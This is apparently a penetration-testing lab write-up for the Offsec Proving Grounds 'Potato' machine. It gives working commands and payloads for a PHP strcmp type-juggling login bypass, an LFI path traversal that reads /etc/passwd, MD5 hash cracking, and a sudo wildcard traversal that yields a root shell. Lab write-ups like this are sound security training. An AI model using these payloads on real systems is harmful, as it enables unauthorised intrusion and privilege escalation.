---
layout: post
title: "Offsec Proving Grounds - Potato Walkthrough"
subtitle: "Easy Difficulty"
date: 2026-02-28
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, php-type-juggling, auth-bypass, lfi, ftp-anon]
img: ":2026-02-28-potato/thumbnail.png"
image_viewer_on: false
image_lazy_loader_on: false
---

## Overview

**potato** — Linux · Easy Difficulty

Attack surface: php-type-juggling, auth-bypass, lfi, ftp-anon, hash-crack, sudo-traversal.

**local.txt:** `— webadmin`
**proof.txt:** `— root`

## Vulnerabilities

| Vulnerability | Service | Impact |
|--------------|---------|--------|
| Anonymous FTP → source code disclosure | ProFTPD (port 2112) | index.php.bak leaks auth logic |
| PHP type juggling (strcmp + array bypass) | Custom PHP app /admin | Auth bypass → dashboard access |
| Local File Inclusion | dashboard.php?page=log | /etc/passwd leak → webadmin hash |
| Weak MD5 password hash | webadmin hash | john cracks → dragon |
| Sudo wildcard path traversal | `/bin/nice /notes/*` | Root via `../home/webadmin/pwn.sh` |

## Findings

**Attack chain:**

1. Nmap → ports 22, 80, 2112 (ProFTPD)
2. Anonymous FTP → `index.php.bak` → reveals strcmp-based auth
3. PHP type juggling → `password[]=""` bypasses strcmp → `/admin` dashboard
4. LFI on Logs page → `file=../../../../../etc/passwd` → webadmin MD5 hash
5. john cracks hash → `webadmin:dragon`
6. SSH as webadmin → local.txt
7. `sudo -l` → `/bin/nice /notes/*` → path traversal → root

---

# Recon

## Port Scan

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH |
| 80 | HTTP | Apache |
| 2112 | FTP | ProFTPD (anonymous login allowed) |

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

---

## Enumeration

### Anonymous FTP (port 2112)

```bash
ftp 192.168.117.101 2112
# username: anonymous
# password: (blank or any email)
get index.php.bak
get welcome.msg
```

`index.php.bak` reveals the auth logic:

```php
$pass= "potato"; //note Change this password regularly
if (strcmp($_POST['username'], "admin") == 0  && strcmp($_POST['password'], $pass) == 0) {
```

`strcmp()` with `==` (loose comparison) — vulnerable to type juggling.

### Web — Directory Fuzzing

```bash
feroxbuster -u http://192.168.117.101 -C 403 404 405 503 -x php,txt,html -t 5 -r -q
# /admin (301)
```

---

## Initial Foothold

### PHP Type Juggling — Auth Bypass

`strcmp()` returns `NULL` when passed an array instead of a string. `NULL == 0` is `true` in PHP loose comparison — authentication bypassed.

**Burp intercept the POST to `/admin/index.php?login=1` and change:**

```
username=admin&password[]=
```

Result: authenticated as admin, redirected to dashboard.

### LFI — /etc/passwd

Dashboard Logs page sends:

```
POST /admin/dashboard.php?page=log
file=log_01.txt
```

**Change to:**

```
file=../../../../../etc/passwd
```

Output includes:

```
webadmin:$1$webadmin$3sXBxGUtDGIFAcnNTNhi6/:1001:1001:webadmin,,,:/home/webadmin:/bin/bash
```

### Hash Cracking

```bash
echo 'webadmin:$1$webadmin$3sXBxGUtDGIFAcnNTNhi6/:1001:1001:webadmin,,,:/home/webadmin:/bin/bash' > pass.txt
john pass.txt --wordlist=/usr/share/wordlists/rockyou.txt
# webadmin:dragon
```

### SSH

```bash
ssh webadmin@192.168.117.101
# password: dragon
```

---

## Users & Credentials

| User | Password | Source |
|------|----------|--------|
| webadmin | `dragon` | MD5 hash from LFI → john |

---

## Privilege Escalation

### Sudo Path Traversal

```bash
sudo -l
# (ALL : ALL) /bin/nice /notes/*
```

Can't write to `/notes/` — but the wildcard `*` doesn't restrict path traversal:

```bash
echo "/bin/bash" > /home/webadmin/pwn.sh
chmod +x /home/webadmin/pwn.sh
sudo /bin/nice /notes/../home/webadmin/pwn.sh
# root shell
```

**Why it works:** sudo allows `/bin/nice /notes/*` but `*` is expanded by the shell before sudo evaluates it. The path `notes/../home/webadmin/pwn.sh` resolves outside `/notes/` and executes as root.

```bash
hostname && whoami && cat /root/proof.txt && ip a
```
